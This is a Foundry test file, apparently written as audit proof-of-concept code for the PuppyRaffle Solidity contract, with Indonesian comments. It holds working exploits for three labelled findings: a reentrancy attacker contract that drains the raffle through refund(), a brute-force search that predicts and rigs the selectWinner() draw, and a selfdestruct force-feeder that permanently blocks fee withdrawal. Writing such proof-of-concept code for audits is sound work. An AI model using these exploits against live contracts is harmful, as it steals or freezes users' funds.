// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

/// @notice PoC mandiri Flight 0 — ditulis dari pembacaan src/PuppyRaffle.sol.
/// @notice F-PR-01: reentrancy di refund() | F-PR-02: RNG selectWinner() dapat diprediksi
/// @notice F-PR-03: withdrawFees() di-DoS permanen dengan 1 wei paksa.
contract ReentrancyAttacker {
    PuppyRaffle public raffle;
    uint256 public entranceFee;
    uint256 public reentries;

    constructor(PuppyRaffle _raffle, uint256 _fee) public {
        raffle = _raffle;
        entranceFee = _fee;
    }

    function enter() external payable {
        address[] memory players = new address[](1);
        players[0] = address(this);
        raffle.enterRaffle{value: entranceFee}(players);
    }

    function attack(uint256 playerIndex) external {
        raffle.refund(playerIndex);
    }

    receive() external payable {
        // Selama masih ada dana >= 1 tiket, panggil refund lagi:
        // players[index] belum dihapus (state update terjadi SETELAH sendValue),
        // jadi require(playerAddress == msg.sender) tetap lolos.
        if (address(raffle).balance >= entranceFee && reentries < 10) {
            reentries++;
            uint256 idx = raffle.getActivePlayerIndex(address(this));
            raffle.refund(idx);
        }
    }
}

/// @notice Helper: kirim 1 wei paksa ke target via selfdestruct (tidak butuh receive()).
contract ForceFeeder {
    function feed(address payable target) external {
        selfdestruct(target);
    }
}

contract PoCPuppyRaffle is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address playerOne = address(1);
    address playerTwo = address(2);
    address playerThree = address(3);
    address playerFour = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(entranceFee, feeAddress, duration);
    }

    /// @notice F-PR-01 (High): refund() mengirim ETH sebelum menghapus pemain.
    /// @notice Penyerang masuk 1 tiket (1 ETH), lalu refund berulang dan menguras
    /// @notice seluruh saldo kontrak (5 ETH: 4 pemain jujur + 1 penyerang).
    function testPoCRefundReentrancyDrainsRaffle() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        ReentrancyAttacker attacker = new ReentrancyAttacker(puppyRaffle, entranceFee);
        vm.deal(address(attacker), 10 ether);
        attacker.enter{value: entranceFee}();

        uint256 raffleBefore = address(puppyRaffle).balance; // 5 ETH
        uint256 attackerBefore = address(attacker).balance; // 9 ETH
        assertEq(raffleBefore, 5 ether);

        uint256 attackerIndex = puppyRaffle.getActivePlayerIndex(address(attacker));
        attacker.attack(attackerIndex);

        console.log("Raffle balance after attack:", address(puppyRaffle).balance);
        console.log("Attacker balance after attack:", address(attacker).balance);
        console.log("Reentrant refund calls:", attacker.reentries());

        // Penyerang hanya berhak atas 1 ETH (refund tiketnya sendiri),
        // tapi menerima 5 ETH dan kontrak kosong.
        assertEq(address(puppyRaffle).balance, 0);
        assertEq(address(attacker).balance, attackerBefore + 5 ether);
        assertEq(puppyRaffle.players(attackerIndex), address(0));
    }

    /// @notice F-PR-02 (Medium): winnerIndex sepenuhnya ditentukan input publik
    /// @notice (msg.sender, block.timestamp, block.difficulty) SEBELUM transaksi.
    /// @notice Penyerang mensimulasikan ke depan, lalu hanya memanggil
    /// @notice selectWinner() pada timestamp di mana ia menang.
    function testPoCSelectWinnerRandomnessIsPredictable() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        // Cari timestamp (setelah durasi) di mana playerFour (index 3) menang.
        uint256 start = block.timestamp + duration + 1;
        uint256 winningTimestamp;
        for (uint256 t = start; t < start + 10000; t++) {
            uint256 winnerIndex =
                uint256(keccak256(abi.encodePacked(playerFour, t, block.difficulty))) % players.length;
            if (winnerIndex == 3) {
                winningTimestamp = t;
                break;
            }
        }
        require(winningTimestamp != 0, "no winning timestamp found in window");

        uint256 balanceBefore = address(playerFour).balance;
        vm.warp(winningTimestamp);
        vm.roll(block.number + 1);

        vm.prank(playerFour);
        puppyRaffle.selectWinner();

        console.log("Winner:", puppyRaffle.previousWinner());
        assertEq(puppyRaffle.previousWinner(), playerFour);
        assertEq(address(playerFour).balance, balanceBefore + ((entranceFee * 4) * 80 / 100));
        assertEq(puppyRaffle.balanceOf(playerFour), 1);
    }

    /// @notice F-PR-03 (Medium): withdrawFees() menuntut balance == totalFees persis.
    /// @notice Siapa saja bisa mengirim 1 wei paksa (selfdestruct) sehingga syarat
    /// @notice itu gagal selamanya — fee terkunci, tidak ada jalan keluar.
    function testPoCWithdrawFeesBrickedByOneWei() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        uint256 fees = uint256(puppyRaffle.totalFees()); // 20% dari 4 ETH = 0,8 ETH
        assertEq(fees, 0.8 ether);
        assertEq(address(puppyRaffle).balance, fees);

        // Serangan: 1 wei paksa masuk lewat selfdestruct.
        ForceFeeder feeder = new ForceFeeder();
        vm.deal(address(feeder), 1 wei);
        feeder.feed(payable(address(puppyRaffle)));
        assertEq(address(puppyRaffle).balance, fees + 1 wei);

        // withdrawFees sekarang revert — dan tidak ada cara mengembalikan 1 wei itu.
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        puppyRaffle.withdrawFees();

        assertEq(address(feeAddress).balance, 0);
        assertEq(uint256(puppyRaffle.totalFees()), fees);
    }
}
